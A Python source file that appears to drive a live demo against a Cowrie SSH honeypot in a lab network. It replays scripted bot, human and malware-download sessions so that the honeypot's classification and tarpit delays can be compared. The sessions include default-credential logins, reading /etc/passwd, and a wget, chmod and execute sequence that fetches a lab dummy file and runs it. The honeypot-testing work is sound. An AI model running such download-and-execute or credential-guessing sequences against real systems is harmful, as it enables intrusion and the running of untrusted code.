"""Live demo driver: plays three short attacker sessions against Cowrie in t15-lab.

Acts (all inside ``lab.network_cidr``; target checks are reused from ``SSHTransport``):
  bot      scripted recon (uname, cpuinfo, free, ps, crontab) at machine speed   -> expected: automated_bot / tarpit_delay (~1.5 s per command)
  human    typed by hand, irregular pauses        -> expected: human_interactive / mock_rich_output
  malware  fetches the lab's inert dummy file     -> expected: malware_delivery

Every command prints its round-trip time, so the tarpit is visible. Run the same acts against the static
Cowrie (snapshot ``s2-lab-clean-isolated``) to show the difference side by side.

    python -m sandbox.demo.demo_attacker --act all
"""
from __future__ import annotations

import argparse
import random
import sys
import time
from dataclasses import dataclass

import paramiko

from src.common.config import default_config
from src.m5_sandbox_eval.lab_traffic_gen.scenarios import DUMMY_PAYLOAD_URL
from src.m5_sandbox_eval.lab_traffic_gen.transports import SSHTransport


@dataclass(frozen=True)
class Act:
    key: str
    title: str
    expect: str
    user: str
    password: str
    commands: tuple[str, ...]
    gap: tuple[float, float]  # pause between commands (s)
    typed: bool = False       # simulate keystrokes


ACTS: dict[str, Act] = {
    "bot": Act(
        "bot", "Act 1 - automated bot (scripted recon at machine speed)",
        "automated_bot -> tarpit_delay at the first confident command (~1.5 s); see README for why it does not persist",
        "root", "admin",
        ("uname -a", "cat /proc/cpuinfo", "free -m", "ls -la /", "ps aux", "crontab -l"),
        (0.03, 0.08),
    ),
    "human": Act(
        "human", "Act 2 - human exploring by hand",
        "human_interactive -> mock_rich_output (richer fake output)",
        "admin", "letmein",
        ("ls -la", "cd /etc", "cat /etc/passwd", "pwd", "whoami", "ls -lz", "cd /var/log", "ps aux", "history", "exit"),
        (0.2, 1.2), typed=True,
    ),
    "malware": Act(
        "malware", "Act 3 - malware download (inert lab file)",
        "malware_delivery",
        "root", "toor",
        ("cd /tmp", f"wget {DUMMY_PAYLOAD_URL}", "chmod +x dummy.sh", "./dummy.sh", "exit"),
        (0.4, 0.9),
    ),
}
ORDER = ("bot", "human", "malware")


def _type_line(chan: paramiko.Channel, text: str, rng: random.Random) -> None:
    for ch in text:
        chan.send(ch)
        time.sleep(rng.uniform(0.01, 0.04))
    chan.send("\n")


def run_act(act: Act, tx: SSHTransport, *, seed: int, speed: float) -> list[tuple[str, float | None]]:
    rng = random.Random(seed)
    sock = tx._connect()  # lab-subnet checks before and after connecting
    transport = paramiko.Transport(sock)
    results: list[tuple[str, float | None]] = []
    try:
        transport.start_client(timeout=tx.timeout)
        transport.auth_password(act.user, act.password)
        chan = transport.open_session(timeout=tx.timeout)
        chan.get_pty()
        chan.invoke_shell()
        tx._read_until_prompt(chan)
        for cmd in act.commands:
            time.sleep(rng.uniform(*act.gap) * speed)
            t0 = time.perf_counter()
            if act.typed:
                _type_line(chan, cmd, rng)
                t0 = time.perf_counter()  # measure from Enter, not from the first keystroke
            else:
                chan.send(cmd + "\n")
            _, prompt = tx._read_until_prompt(chan)
            ms = (time.perf_counter() - t0) * 1000.0
            results.append((cmd, ms if prompt else None))
            print(f"  $ {cmd:<48} {ms:8.0f} ms" + ("" if prompt else "   (session closed)"), flush=True)
            if not prompt:
                break
        try:
            chan.close()
        except (EOFError, OSError, paramiko.SSHException):
            pass
    finally:
        transport.close()
    return results


def main(argv: list[str] | None = None) -> int:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--act", choices=[*ORDER, "all"], default="all")
    p.add_argument("--no-pause", action="store_true", help="do not wait for Enter between acts")
    p.add_argument("--speed", type=float, default=1.0, help="multiply the pauses between commands (0 = none)")
    p.add_argument("--seed", type=int, default=7)
    args = p.parse_args(argv)

    tx = SSHTransport(default_config(), time_scale=1.0)
    print(f"Target: {tx.host}:{tx.port} (checked against lab.network_cidr)\n")
    for key in (ORDER if args.act == "all" else (args.act,)):
        act = ACTS[key]
        print(f"=== {act.title}\n    expected: {act.expect}")
        if not args.no_pause and sys.stdin.isatty():
            input("    Enter to start... ")
        rows = run_act(act, tx, seed=args.seed, speed=args.speed)
        times = [ms for _, ms in rows if ms is not None]
        if times:
            print(f"    -> {len(times)} commands, median {sorted(times)[len(times) // 2]:.0f} ms, "
                  f"max {max(times):.0f} ms\n")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
